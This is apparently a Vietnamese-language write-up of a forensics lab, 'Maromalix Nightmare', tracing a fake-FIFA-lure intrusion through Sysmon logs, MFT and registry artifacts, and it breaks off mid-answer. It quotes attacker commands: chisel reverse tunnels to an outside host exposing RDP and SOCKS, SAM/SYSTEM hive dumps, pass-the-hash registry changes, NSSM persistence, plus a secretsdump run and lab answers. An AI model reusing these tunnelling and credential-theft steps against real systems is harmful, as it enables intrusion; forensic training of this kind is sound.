# Maromalix Nightmare

A deal was stolen before it was ever signed. Someone got in, found exactly what they needed, and vanished. Your job is to prove it.

## Scenario

Maromalix is a mid-sized data analytics firm that spent eighteen months competing for a global sports-data partnership worth more than any contract in their history. The kind of deal that changes a company's trajectory. They prepared thoroughly, priced carefully, and submitted with confidence. They lost. To a competitor whose proposal matched their internal figures with a precision that cannot be explained by research or coincidence.

Leadership suspects the bid was stolen before it was submitted. A workstation in the finance team logged unusual activity in the hours before the deadline, and the deeper the initial review went, the more deliberate that activity looked. Someone moved through this network quietly and patiently, working from one machine to the next and opening file after file not seizing everything within reach, but searching, discarding most of what they found, until they reached the one thing they had been sent to take.

You have been brought in to reconstruct what happened. The logs remember. Start there.

## Questions

### Initial Access

#### **Q1:** In the weeks before the World Cup, promoted ads on Facebook were pushing users toward fake FIFA 2026 ticketing and fan-services sites. One of Maromalix's finance employees took the bait, landed on one of these pages, and downloaded what looked like an official FIFA fan-ID verification tool. What is the domain that served the lure, and what is the file name of the downloaded executable?

```jsx
event.code: 15
```

![image.png](image.png)

Phát hiện file `FIFA2026_FanID_Verifier_v2.1.exe`

Tìm được `HostUrl`  chứa URL tải file `[ZoneTransfer] ZoneId=3 HostUrl=http://18.199.178.251/FIFA2026_FanID_Verifier_v2.1.exe`

![image.png](image%201.png)

Đã truy vết theo GUID của process trên và điều tra id 3, 22 có liên quan tới địa chỉ ip `18.199.178.251` nhưng không tìm ra được gì có ích, tiến hành điều tra logs trình duyệt của user `omar.hassan`

Chạy `hindsight_gui.exe`. Mở trình duyệt tới [http://localhost:8080](http://localhost:8080/)

**Chỉ định Profile Path của Omar:**

```jsx
C:\Users\Administrator\Desktop\Start Here\Artifacts\WKSTN-01\uploads\auto\C%3A\Users\omar.hassan\AppData\Local\Microsoft\Edge\User Data\Default
```

![image.png](image%202.png)

![image.png](image%203.png)

Lọc `type: download`  thấy url khả nghi với đường dẫn đến file khả nghi đã tìm thấy trước đó: [http://fifa.tax/FIFA2026_FanID_Verifier_v2.1.exe](http://fifa.tax/FIFA2026_FanID_Verifier_v2.1.exe) ở mốc giờ `2026-06-21 04:40:06.794`

| Trường | Đáp án |
| --- | --- |
| Lure domain | fifa.tax |
| Downloaded executable | `FIFA2026_FanID_Verifier_v2.1.exe` |
| Full download URL | [http://fifa.tax/FIFA2026_FanID_Verifier_v2.1.exe](http://fifa.tax/FIFA2026_FanID_Verifier_v2.1.exe) |
| Victim | `omar.hassan` |
| Workstation | `WKSTN-01` |

→ `fifa.tax, FIFA2026_FanID_Verifier_v2.1.exe`

#### Q2: This lure belongs to a much larger fraud operation that abused promoted Facebook ads and thousands of pixel-perfect fake FIFA ticketing sites to target millions of 2026 World Cup fans. Search open threat intelligence for reporting tied to this lure domain and identify the campaign it is associated with. What is the campaign name?

[https://www.group-ib.com/blog/ghost-stadium-football-fraud](https://www.group-ib.com/blog/ghost-stadium-football-fraud/)

→ Tìm thấy domain độc hại xuất hiện trong IOCs của `GHOST STADIUM`

#### Q3: Which employee fell for the lure and executed the downloaded file, and at what time (UTC) did they run it?

Quay lại Elastic, dựa trên `host.name` tìm thấy từ câu 1 và tìm event 3 để phát hiện kết nối tới ip khả nghi: `18.199.178.251` 

```jsx
event.code:"3" and
host.name:"WKSTN-01.maromalix.corp" and
@timestamp >= "2026-06-21T11:35:00Z" and
@timestamp <= "2026-06-21T11:42:30Z"
```

![image.png](image%204.png)

Truy vết theo `ProcessGuid: {c73af8d8-ce1e-6a37-9012-000000005400}` của event này để tìm ra thời gian nạn nhân chạy file độc hại.

```jsx
event.code:"1" and
winlog.event_data.ProcessGuid:"{c73af8d8-ce1e-6a37-9012-000000005400}"
```

![image.png](image%205.png)

→ `omar.hassan, 2026-06-21 11:42`

### Credential Access

Kiểm tra các tiến trình con từ Guid của malware:

```jsx
event.code:"1" and
winlog.event_data.ParentProcessGuid:
"{c73af8d8-ce1e-6a37-9012-000000005400}"
```

![image.png](image%206.png)

Xuất hiện 11 events. Sau khi thực thi thành công payload `FIFA2026_FanID_Verifier_v2.1.exe`, attacker bắt đầu thực hiện các hoạt động reconnaissance trên workstation `WKSTN-01` dưới ngữ cảnh người dùng `MAROMALIX\omar.hassan`. Các lệnh được sử dụng tập trung vào xác định danh tính, kiểm tra quyền hiện tại, tìm kiếm dữ liệu credential trên hệ thống và xác định trình duyệt đang hoạt động.

1. Host and User Enumeration

**11:43:38 UTC – Identify Current User**

```bash
C:\Windows\system32\cmd.exe /C whoami
```

Attacker sử dụng `whoami` để xác định tài khoản Windows đang thực thi các hoạt động trên máy.

**11:43:57 UTC – Enumerate User Privileges**

```bash
C:\Windows\system32\cmd.exe /C whoami /all
```

Lệnh `whoami /all` được sử dụng để thu thập thông tin chi tiết về tài khoản hiện tại, bao gồm Security Identifier (SID), các nhóm người dùng và privileges đang được cấp.

2. Credential and Browser Discovery

**11:44:07 UTC – Search for Credential-related Files**

```bash
C:\Windows\system32\cmd.exe /C dir /s /b C:\Users\*password* C:\Users\*cred*
```

Attacker thực hiện tìm kiếm đệ quy trong các thư mục người dùng, sử dụng các pattern `password` và `cred` để xác định những file có khả năng chứa thông tin xác thực.

**11:44:20 UTC – Browser Software Enumeration through Registry**

```bash
C:\Windows\system32\cmd.exe /C reg query HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s /f "browser"
```

Registry được truy vấn để tìm các thông tin liên quan đến phần mềm trình duyệt đã cài đặt trên hệ thống.

**11:44:34 UTC – Installed Software Enumeration**

```bash
C:\Windows\system32\cmd.exe /C wmic product get name,version
```

Attacker sử dụng WMIC để liệt kê tên và phiên bản các sản phẩm phần mềm được Windows Installer ghi nhận.

**11:44:48 UTC – Running Browser Enumeration**

```bash
C:\Windows\system32\cmd.exe /C tasklist /v | findstr /i "edge chrome firefox brave iexplore"
```

Đây là bước xác định những trình duyệt đang thực sự chạy trên workstation. Lệnh sử dụng `tasklist /v` để liệt kê tiến trình chi tiết, sau đó lọc kết quả bằng `findstr` với các tên trình duyệt phổ biến.

3. Browser Credential Extraction

**11:45:43 UTC – Execute EdgeSavedPasswordsDumper.exe**

```
C:\Users\omar.hassan\Downloads\EdgeSavedPasswordsDumper.exe
```

Sau khi xác định trình duyệt Edge đang hoạt động, attacker thực thi `EdgeSavedPasswordsDumper.exe`, một executable chuyên dụng cho hoạt động thu thập thông tin đăng nhập được lưu trong Microsoft Edge.

Sự xuất hiện của công cụ này đánh dấu bước chuyển từ reconnaissance sang credential access. Việc xác định chính xác browser process bị truy cập và quyền truy cập memory cần được đối chiếu với Sysmon Event ID 10 (Process Access).

4. Establish Command and Control Tunnel

**12:10:58 UTC – Initial Chisel Connection**

```bash
chisel.exe client --keepalive 30s --max-retry-count -1 --max-retry-interval 1m --auth "svc_chisel_mgmt:TempTunnelPermit8443#" <https://phantom-pipe-v49.sphinky.workers.dev> R:127.0.0.1:13389:127.0.0.1:3389
```

Attacker triển khai `chisel.exe` để thiết lập kết nối tunnel tới `phantom-pipe-v49.sphinky.workers.dev`. Cấu hình remote port forwarding chuyển tiếp kết nối tới dịch vụ RDP trên localhost của workstation thông qua cổng 13389 ở phía server.

**12:18:34 UTC – Terminate Existing Chisel Process**

```bash
C:\Windows\system32\cmd.exe /C taskkill /F /IM chisel.exe
```

Attacker chủ động kết thúc tiến trình Chisel đang chạy.

**12:18:54 UTC – Re-establish Tunnel Using Payload Server**

```bash
chisel.exe client --keepalive 30s --max-retry-count -1 --max-retry-interval 1m --auth "svc_chisel_mgmt:TempTunnelPermit8443#" <http://18.199.178.251:8443> R:127.0.0.1:13389:127.0.0.1:3389
```

Chisel được khởi chạy lại, lần này kết nối trực tiếp tới `18.199.178.251:8443`. Cấu hình remote forwarding tiếp tục sử dụng cổng 13389 để chuyển tiếp kết nối tới RDP trên cổng 3389 của workstation.

**12:48:00 UTC – Establish Additional SOCKS Tunnel**

```bash
chisel.exe client --keepalive 30s --max-retry-count -1 --max-retry-interval 1m --auth "svc_chisel_mgmt:TempTunnelPermit8443#" <http://18.199.178.251:8443> R:13450:socks
```

Attacker tiếp tục sử dụng cùng Chisel server và cấu hình xác thực, đồng thời thiết lập thêm một remote SOCKS endpoint trên cổng 13450.

5. Summary

Chuỗi hoạt động cho thấy attacker tiến hành reconnaissance trên `WKSTN-01`, tìm kiếm các file có khả năng chứa credentials, xác định phần mềm và trình duyệt đang hoạt động, sau đó thực thi công cụ thu thập mật khẩu đã lưu trong Microsoft Edge.

Sau hoạt động credential access ban đầu, attacker triển khai Chisel để thiết lập đường hầm mạng phục vụ truy cập từ xa. Cấu hình tunnel được thay đổi từ một hostname thuộc `workers.dev` sang địa chỉ IP `18.199.178.251:8443`, sau đó bổ sung SOCKS forwarding.

Các sự kiện này thể hiện quá trình chuyển từ host reconnaissance và credential collection sang việc thiết lập remote access infrastructure, tạo điều kiện cho những hoạt động hậu xâm nhập tiếp theo.

#### Q4: Once on the host, the loader started hunting for stored secrets, first sweeping the user directories for files with credential-related names then checking which web browsers were currently running. What is the exact command the attacker used to enumerate the running browsers?

![image.png](image%207.png)

→ `C:\Windows\system32\cmd.exe /C tasklist /v | findstr /i "edge chrome firefox brave iexplore"`

#### Q5: Having identified the running browser, the attacker dropped a purpose-built tool to steal its saved credentials. What is the name of that executable, and what is the GitHub username of the researcher behind this tool?

![image.png](image%208.png)

→ `EdgeSavedPasswordsDumper.exe, L1v1ng0ffTh3L4N`

#### Q6: The dumper accessed the running browser process to steal its saved credentials. What is the target browser process’s PID, and what hexadecimal access mask was granted to the dumper when it accessed that process?

Điều tra thử với `Sysmon Event ID 10 - Process Access` với SourceImage `EdgeSavedPasswordsDumper.exe` có được bên trên. Event này ghi nhận một process mở hoặc truy cập process khác.

```jsx
host.name: "WKSTN-01.maromalix.corp"
and event.code: "10"
and winlog.event_data.SourceImage: "*EdgeSavedPasswordsDumper.exe"
```

| Trường | Giá trị |
| --- | --- |
| Workstation | WKSTN-01.maromalix.corp |
| Thời điểm | 2026-06-21 11:45:45.625 UTC |
| Dumper process | `EdgeSavedPasswordsDumper.exe` |
| Dumper PID | 12948 |
| Target process | `msedge.exe` |
| Target browser PID | 13424 |
| GrantedAccess | `0x1410` |
| Technique được gắn nhãn | T1055.001 – Dynamic-link Library Injection |

→ `13424, 0x1410`

#### Q7: We can't confirm exactly which credentials the attacker walked away with, but right after the theft he began setting up a tunnel so he could RDP into the private network. What tool did he use to build this tunnel, and what address did it first connect out to?

![image.png](image%209.png)

→ `chisel, [https://phantom-pipe-v49.sphinky.workers.dev](https://phantom-pipe-v49.sphinky.workers.dev/)` 

#### Q8: The attacker then RDP'd back into the same workstation, and the first thing he did was dump the browser process to look for more credentials. On which workstation was the browser-memory dump created, and what was its final full path after the attacker renamed and moved it?

Tìm Event ID 4624 với Logon Type 10 là Remote Interactive logon:

```jsx
event.code: "4624"
and winlog.event_data.LogonType: "10"
```

![image.png](image%2010.png)

![image.png](image%2011.png)

| Thời gian | TargetUserName | Liên quan đến máy | Nhận định |
| --- | --- | --- | --- |
| 12:51:10 | omar.hassan | `WKSTN-02$` | Bắt đầu xác thực sang máy khác |
| 12:51:24 | omar.hassan | `WKSTN-03$` | Tiếp tục lateral movement |
| 12:58:50 | omar.hassan | `WKSTN-04$` | Mở rộng sang workstation thứ ba |
| 13:18:03 | Administrator | `WKSTN-01$` | Xuất hiện tài khoản Administrator |
| 13:26:57 | Administrator | `WKSTN-03$` | Tiếp tục xác thực với Administrator |

Tất cả đều có Source IP: `10.10.11.51`

Địa chỉ này trùng với IP nguồn mà Sysmon trước đó ghi nhận trên WKSTN-01. Vì vậy, khả năng cao WKSTN-01 là máy khởi phát các kết nối này.

Đặc biệt, `Chisel SOCKS` được khởi chạy lúc 12:48:00, chỉ khoảng 3 phút trước lần đăng nhập omar.hassan đầu tiên.

Điều tra thêm process trên WKSTN-01 trong khoảng thời gian ghi nhận user Administrator:

```jsx
host.name: "WKSTN-01.maromalix.corp"
and event.code: "1"
and @timestamp >= "2026-06-21T13:17:00Z"
and @timestamp <= "2026-06-21T13:26:00Z"
```

![image.png](image%2012.png)

![image.png](image%2013.png)

![image.png](image%2014.png)

![image.png](image%2015.png)

| Thời gian | Sự kiện | Ý nghĩa |
| --- | --- | --- |
| 13:17:30 | WmiPrvSE.exe thực thi lệnh | Có hoạt động điều khiển từ xa qua WMI |
| 13:17:40 | Thay đổi LocalAccountTokenFilterPolicy = 1 | Điều chỉnh chính sách remote UAC |
| 13:17:45 | Thay đổi DisableRestrictedAdmin = 0 | Điều chỉnh cấu hình Restricted Admin |
| 13:18:03 | Administrator đăng nhập RDP vào WKSTN-01 | Xác nhận phiên RemoteInteractive |
| 13:20:13 | Edge khởi chạy dưới profile Administrator | Có hoạt động browser trong phiên này |

Đọc được lệnh powershell khả nghi từ user omar.hassan trong máy 01:

![image.png](image%2016.png)

Chuyển sang điều tra MFT trong artifacts lab đã cấp bằng `MFTECmd:`

```jsx
$mft = 'C:\Users\Administrator\Desktop\Start Here\Artifacts\WKSTN-01\uploads\ntfs\%5C%5C.%5CC%3A\$MFT'
New-Item -ItemType Directory -Force -Path 'C:\DFIR\MFTE_Output'
MFTECmd.exe -f $mft --csv 'C:\DFIR\MFTE_Output' --csvf 'WKSTN-01_MFT.csv'
```

![image.png](image%2017.png)

Đọc file `WKSTN-01_MFT.csv` bằng Timeline Explorer:

![image.png](image%2018.png)

Khi lọc theo File Size lớn nhất trong ngày đang được điều tra, thấy ngay một file tên `Bookmarks` ở dường dẫn `.\Users\omar.hassan\AppData\Local\Microsoft\Edge\User Data\Default`  với kích thước 633 MB ghi nhận được tạo vào lúc `2026-06-21 12:22:28` .

Tại sao file này đáng nghi?

Bởi vì `Bookmarks` của Edge thông thường là file JSON chứa thông tin bookmark, không phải một file có kích thước hơn 633 MB.

Một file lớn bất thường được đặt tên giống file hệ thống của trình duyệt là một dấu hiệu rất đáng chú ý của hành vi masquerading.

![image.png](image%2019.png)

Tìm thêm bên dưới một lúc ta lại tìm được `creds.txt` được tạo ở `2026-06-21 12:25:06` - không lâu sau khi file `Bookmarks`được tạo → Càng làm rõ câu lệnh Powershell mà ta đang nghi ngờ bên trên nên sẽ tiến hành điều tra sâu hơn.

Thử pivot USN Journel bằng MFTECmd với manh mối là Entry Number ghi nhận tại thời điểm file Bookmarks được tạo `31683` .

```jsx
$base = 'C:\Users\Administrator\Desktop\Start Here\Artifacts\WKSTN-01\uploads\ntfs\%5C%5C.%5CC%3A'

$usn = Join-Path $base '$Extend\$UsnJrnl%3A$J'

New-Item -ItemType Directory -Force -Path 'C:\DFIR\USN_Output'

MFTECmd.exe -f $usn --csv 'C:\DFIR\USN_Output' --csvf 'WKSTN-01_USN.csv'
```

![image.png](image%2020.png)

![image.png](image%2021.png)

Ta tìm thấy các bản ghi USN liên quan đến file reference `31683/24`:

| Thời gian | Reason | Parent Entry |
| --- | --- | --- |
| 12:23:04 | RenameNewName | 523669 |
| 12:23:17 | RenameOldName | 523669 |
| 12:23:17 | RenameNewName | 524404 |

**Parent Entry `524404` tương ứng với thư mục:**

```
C:\Users\omar.hassan\AppData\Local\Microsoft\Edge\User Data\Default
```

> Điều này cho thấy file đã trải qua hoạt động đổi tên/di chuyển, và vị trí cuối cùng được ghi nhận nằm trong thư mục Edge Default.
> 

> **Đây chính là loại evidence mà Q8 yêu cầu: file được đổi tên và di chuyển trước khi nằm ở vị trí cuối cùng.**
> 

**Trước đó, trong PowerShell history của Omar, ta tìm được:**

```
.\strings.exe
.\strings.exe -n 8 .\Bookmarks > creds.txt
```

- `strings.exe`: trích xuất các chuỗi có thể đọc được từ file.
- `n 8`: chỉ lấy chuỗi có độ dài tối thiểu 8 ký tự.
- `.\Bookmarks`: file đầu vào.
- `> creds.txt`: ghi kết quả vào `creds.txt`.

MFT cũng ghi nhận:

| File | Kích thước | Thời gian |
| --- | --- | --- |
| `Bookmarks` | 664,177,534 bytes | Tạo 12:22:28 |
| `creds.txt` | 63,160,688 bytes | Tạo 12:25:06, sửa đổi đến 12:32:50 |

Đây là mối liên hệ cực kỳ quan trọng:

1. Một file lớn bất thường được đặt tên `Bookmarks`.
2. File được chuyển vào thư mục Edge Default.
3. Attacker chạy `strings.exe` trên file đó.
4. Kết quả được ghi ra `creds.txt`.

→ `WKSTN-01,C:\Users\omar.hassan\AppData\Local\Microsoft\Edge\User Data\Default\Bookmarks`

#### Q9: The employee didn't save his workstation credentials in the browser password manager, but we suspect he kept them in one of his Notion notes. Recover and provide the credentials the attacker used to access the employee's Notion.

![image.png](image%2022.png)

File Bookmarks đang nằm ở `C:\Users\Administrator\Desktop\Start Here\Artifacts\WKSTN-01\uploads\auto\C%3A\Users\omar.hassan\AppData\Local\Microsoft\Edge\User
Data\Default\Bookmarks`

Dùng Autopsy để điều tra disk, bật ingest keyword search:

![image.png](image%2023.png)

![image.png](image%2024.png)

Tìm ra được credential để đăng nhập notion sau vài lần dò.

→ `omar.hassan.fin@gmail.com:N0tion@Omar24`

### Privilege Escalation

#### Q10: The first compromised user had only normal permissions, so the attacker dropped a binary to elevate his privileges. What is the full path of this executable, and which Microsoft Defender DLL did it load?

Trước tiên kiểm tra xem có file nào khả nghi được drop quanh khoảng thời gian ta đang điều tra:

```jsx
host.name: "WKSTN-01.maromalix.corp"
and event.code: "11"
and @timestamp >= "2026-06-21T12:15:00Z"
and @timestamp <= "2026-06-21T12:40:00Z"
and winlog.event_data.TargetFilename: *exe
```

![image.png](image%2025.png)

Có thể thấy file Payload `FIFA2026_FanID_Verifier_v2.1.exe` sẽ drop 2 file `strings.exe` và `RougePlanet.exe` trông khá khả nghi.

![image.png](image%2026.png)

Search tên file thì ra ngay một vài thông tin ghi nhận đây là mã độc phục vụ cho việc leo quyền, phù hợp với nội dung câu hỏi hiện tại.

Kiểm tra id 7 để xem rõ hơn file này có load DLL nào hay không:

```jsx
host.name: "WKSTN-01.maromalix.corp"
and event.code: "7"
and @timestamp >= "2026-06-21T12:15:00Z"
and @timestamp <= "2026-06-21T12:40:00Z"
and winlog.event_data.Image: "*RoguePlanet.exe"
```

![image.png](image%2027.png)

| **Thông tin** | **Giá trị** |
| --- | --- |
| Workstation | `WKSTN-01` |
| Executable | `RoguePlanet.exe` |
| Full path | `C:\\Users\\omar.hassan\\Downloads\\RoguePlanet.exe` |
| DLL được load | `MpClient.dll` |
| DLL full path | `C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26050.15-0\\MpClient.dll` |
| Process ID | `8448` |
| Thời điểm | `2026-06-21 12:28:18.161 UTC` |
| Technique | `T1574.002 – DLL Side-Loading` |

Điểm đáng chú ý là `MpClient.dll` có chữ ký Microsoft hợp lệ. Điều đó không chứng minh executable `RoguePlanet.exe` cũng đáng tin cậy. Đây chính là dấu hiệu cần chú ý khi điều tra DLL side-loading.

→ `C:\Users\omar.hassan\Downloads\RoguePlanet.exe, mpclient.dll`

#### Q11: That elevation attempt was blocked because Defender was up to date. To confirm this for himself, the attacker ran a PowerShell cmdlet that returns the host's current protection state, including its antimalware engine version. What is the AMEngineVersion of this workstation that the attacker found out about?

Bây giờ ta cần phân biệt ba version của Microsoft Defender:

- `AMEngineVersion`: phiên bản antimalware engine mà Q11 hỏi.
- `AMProductVersion`: phiên bản sản phẩm.
- `MpClient.dll FileVersion`: phiên bản DLL/platform mà ta thấy ở Q10.

![image.png](image%2028.png)

Ta đã tìm được `Get-MpComputerStatus | Select-Object *version, *updated, *age`  trong `ConsoleHost_history.txt` trước đó, lệnh này trả về object trạng thái Defender, trong đó có thuộc tính AMEngineVersion.

```jsx
host.name: "WKSTN-01.maromalix.corp"
and winlog.channel: "Microsoft-Windows-Windows Defender/Operational"
and @timestamp >= "2026-06-21T12:20:00Z"
and @timestamp <= "2026-06-21T13:15:00Z"
```

![image.png](image%2029.png)

```jsx
Endpoint Protection client health report (time in UTC):
 	Platform version: 4.18.26050.15
 	Engine version: 1.1.26050.11
 	Network Realtime Inspection engine version: 0.0.0.0
 	Antivirus security intelligence version: 1.453.205.0
 	Antispyware security intelligence version: 1.453.205.0
 	Network Realtime Inspection security intelligence version: 0.0.0.0
 	RTP state: Disabled
 	OA state: Disabled
 	IOAV state: Disabled
 	BM state: Disabled
 	Antivirus security intelligence age: 0
 	Antispyware security intelligence age: 0
 	Last quick scan age: 0
 	Last full scan age: 4294967295
 	Antivirus security intelligence creation time: 2026-06-20T23:23:40Z
 	Antispyware security intelligence creation time: 2026-06-20T23:23:40Z
 	Last quick scan start time: 2026-06-21T06:49:40Z
 	Last quick scan end time: 2026-06-21T06:53:06Z
 	Last quick scan source: 2
 	Last full scan start time: 1601-01-01T00:00:00Z
 	Last full scan end time: 1601-01-01T00:00:00Z
 	Last full scan source: 0
 	Product status: 0x00080000
```

| PowerShell property | Health Report | Giá trị |
| --- | --- | --- |
| AMProductVersion | Platform version | 4.18.26050.15 |
| AMEngineVersion | Engine version | 1.1.26050.11 |
| AntivirusSignatureVersion | Antivirus security intelligence version | 1.453.205.0 |

→ `1.1.26050.11`

#### Q12: The attacker then ran a network scan to find reachable hosts and, using the compromised RDP credentials, kept moving from one device to another until he found a machine running an older Defender. What is this workstation, and what is its AMEngineVersion?

```jsx
message: "Endpoint Protection client health report"
and @timestamp >= "2026-06-21T11:00:00Z"
and @timestamp <= "2026-06-21T14:00:00Z"
```

Tìm thấy 11 bản ghi, vào comparison mode để dễ kiểm tra hơn:

![image.png](image%2030.png)

Thấy version `1.1.25040.1` nhỏ hơn các bản ghi khác, kiểm tra thêm chút để tìm hostname.

![image.png](image%2031.png)

Vậy máy WKSTN-04 là máy có phiên bản Defender cũ nhất.

→ `WKSTN-04, 1.1.25040.1` 

#### Q13: On that workstation, the attacker ran his privilege-escalation tool again. Provide the privilege-escalation tool’s execution time in UTC, followed by the PID of the resulting command shell running as SYSTEM. Use the tool’s start time, not the shell’s start time, and omit seconds.

```jsx
host.name: "WKSTN-04.maromalix.corp"
and event.code: "7"
and @timestamp >= "2026-06-21T12:58:00Z"
and @timestamp <= "2026-06-21T14:00:00Z"
and winlog.event_data.ImageLoaded: "*MpClient.dll"
```

![image.png](image%2032.png)

Đường dẫn executable:
`C:\Users\omar.hassan\Desktop\RoguePlanetV2.exe`

Đường dẫn DLL:
`C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25040.2-0\MpClient.dll`

Bây giờ cần phân biệt để tìm đáp án:

- `Tool start time`: thời điểm RoguePlanetV2.exe được tạo process (EID 1).
- `Shell PID`: PID của cmd.exe hoặc powershell.exe được tool tạo ra và chạy dưới NT AUTHORITY\SYSTEM.

```jsx
host.name: "WKSTN-04.maromalix.corp"
and event.code: "1"
and winlog.event_data.Image: "*RoguePlanetV2.exe"
and @timestamp >= "2026-06-21T13:04:00Z"
and @timestamp <= "2026-06-21T13:07:00Z"
```

![image.png](image%2033.png)

Đã có Tool start time: `Jun 21, 2026 @ 13:05:35.145` , giờ tìm tiến trình cmd chạy dưới quyền SYSTEM sau khi tool chạy:

```jsx
host.name: "WKSTN-04.maromalix.corp"
and event.code: "1"
and @timestamp >= "2026-06-21T13:05:35Z"
and @timestamp <= "2026-06-21T13:15:00Z"
and winlog.event_data.User: "NT AUTHORITY\\SYSTEM"
```

![image.png](image%2034.png)

`→ 2026-06-21 13:05, 16360`

#### Q14: Using everything you've gathered about the dropped tool the attacker used to attempt privilege escalation, who is the security researcher behind this tool?

![image.png](image%2035.png)

[https://www.cyderes.com/howler-cell/rogueplanet-windows-zero-day](https://www.cyderes.com/howler-cell/rogueplanet-windows-zero-day)

→ `Nightmare Eclipse`

### Credential Access

#### Q15: Now running as SYSTEM, the attacker's next move was to dump the registry. To which two files did he save this dump?

Có ngay ở query ta tìm được ở câu 13.

`reg save HKLM\SAM C:\Users\omar.hassan\sam.hive`

`reg save HKLM\SYSTEM C:\Users\omar.hassan\sys.hive`

→ `sys.hive, sam.hive`

#### Q16: The attacker suspected that every workstation's local Administrator account shared the same password, so his objective in dumping the hives was to steal the local Administrator hash. Provide the Administrator's NT hash.

Đây là bước phân tích offline hai registry hive vừa thu thập, bây giờ quay lại phân tích disk artifacts. Tuy nhiên lab không cung cấp artifacts for máy 04.

Có một chi tiết rất đáng chú ý:
*The attacker suspected that every workstation's local Administrator account shared the same password.*

Nếu các workstation thực sự dùng cùng mật khẩu Local Administrator, thì NT hash của tài khoản Administrator (RID 500) sẽ giống nhau trên các máy, vì NT hash không sử dụng salt riêng cho từng tài khoản.

Do đó, ta có thể kiểm chứng giả thuyết bằng registry hive của những máy có artifact.

```jsx
$root = "C:\Users\Administrator\Desktop\Start Here\Artifacts"

Get-ChildItem $root -Recurse -Force -File -ErrorAction SilentlyContinue |
Where-Object {
    $_.Name -cin @("SAM", "SYSTEM", "sam.hive", "sys.hive")
} |
Select-Object FullName, Length
```

![image.png](image%2036.png)

Dùng impacket để dump hash:

```jsx
$root = "C:\Users\Administrator\Desk
top\Start Here\Artifacts\WKSTN-01\uploads\auto\C%3A\Windows\System32\config"
>>
>> $sam = Join-Path $root "SAM"
>> $system = Join-Path $root "SYSTEM"
>>
>> $script = (Get-ChildItem . -Recurse -File -Filter "secretsdump.py" |
>>     Select-Object -First 1 -ExpandProperty FullName)
>>
>> py $script -sam $sam -system $system LOCAL
```

```jsx
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Target system bootKey: 0x1dc2b8137b9674261cbe4ca0c97cf4fc
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:82339ec21e37db0ea92d919a22a4fbad:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:5fe35d938d56b56497a3e937b510f6cc:::
```

`Administrator:500:LM_HASH:NT_HASH:::`

→ `82339ec21e37db0ea92d919a22a4fbad`

### Persistence

#### Q17: Before moving back to the other workstations, the attacker made sure to establish persistence. What utility did he use to set it up, and which legitimate service did he masquerade as?

**Utility:** `NSSM` (Non-Sucking Service Manager)
**Legitimate service impersonated:** `AWSLiteAgent`

Chúng ta đã tìm thấy chuỗi lệnh trên WKSTN-04

**13:13:30 UTC — Remove service cũ**

`nssm remove AWSLiteAgent confirm`

**13:13:52 UTC — Cài đặt lại service**

`nssm install AWSLiteAgent .\chisel.exe`

**13:15:17 UTC — Cấu hình tham số Chisel**

```
client --keepalive 30s --max-retry-count -1
--max-retry-interval 1m
https://phantom-pipe-v49.sphinky.workers.dev
R:127.0.0.1:13389:127.0.0.1:3389
```

**13:15:26 UTC — Thiết lập tự khởi động**

`nssm set AWSLiteAgent Start SERVICE_AUTO_START`

Attacker sử dụng NSSM để đăng ký Chisel thành Windows service mang tên AWSLiteAgent, ngụy trang hoạt động persistence dưới tên một service hợp lệ.

→ `NSSM, AWSLiteAgent`

### Lateral Movement

#### Q18: To enable Pass-the-Hash and to disable remote UAC token-filtering for local administrators, the attacker set two registry values for each workstation he tried to connect to. What are the two value names?

Ta từng tìm thấy hai lệnh được thực thi thông qua WMI trên WKSTN-01 lúc 13:17:30 - 13:17:45 UTC:

```jsx
host.name: "WKSTN-01.maromalix.corp"
and event.code: "1"
and @timestamp >= "2026-06-21T13:17:00Z"
and @timestamp <= "2026-06-21T13:26:00Z"
```

1. LocalAccountTokenFilterPolicy

![image.png](image%2037.png)

```bash
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
```

- **Value name:** `LocalAccountTokenFilterPolicy`
- **Value:** `1`
- **Tác dụng:** vô hiệu hóa remote UAC token filtering đối với local administrator accounts, cho phép remote administrative access sử dụng token đầy đủ trong trường hợp phù hợp.

2. DisableRestrictedAdmin

![image.png](image%2038.png)

```bash
reg add HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f
```

- **Value name:** `DisableRestrictedAdmin`
- **Value:** `0`
- **Tác dụng:** cho phép Restricted Admin mode cho RDP, hỗ trợ kịch bản Pass-the-Hash mà không cần gửi mật khẩu dạng plaintext.

→ `LocalAccountTokenFilterPolicy, DisableRestrictedAdmin`

### Collection

#### Q19: Now with high local privileges on each machine, the attacker could reach every user's working files but he wasn't accessing them blindly. Instead he searched File Explorer for specific keywords. What are the 3 keywords common across all the workstations the attacker accessed?

Windows lưu lịch sử truy vấn tìm kiếm của File Explorer trong registry key:
`Software\Microsoft\Windows\CurrentVersion\Explorer\WordWheelQuery`

Mở `NTUSER.DAT` của Administrator bằng Registry Explorer:

3 File cần mở:

| Workstation | NTUSER.DAT |
| --- | --- |
| WKSTN-01 | `...\\WKSTN-01\\uploads\\auto\\C%3A\\Users\\Administrator\\NTUSER.DAT` |
| WKSTN-02 | `...\\WKSTN-02\\uploads\\auto\\C%3A\\Users\\Administrator\\NTUSER.DAT` |
| WKSTN-03 | `...\\WKSTN-03\\uploads\\auto\\C%3A\\Users\\Administrator\\NTUSER.DAT` |

![image.png](image%2039.png)

![image.png](image%2040.png)

![image.png](image%2041.png)

→ `proposal, bid, FIFA`

#### Q20: To understand what the attacker accessed across the three workstations, how many distinct full file paths did the attacker open while using the local Administrator account? Count each full path only once across the combined results, and exclude folder-only entries.

Giờ ta chuyển sang phân tích hoạt động truy cập file của tài khoản Administrator trên ba máy.

Trong profile Administrator của mỗi workstation, kiểm tra:
`C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\`

- `Recent\`
- `AutomaticDestinations\`
- `CustomDestinations\`

**LECmd – phân tích Recent Shortcuts (.lnk):**

```powershell
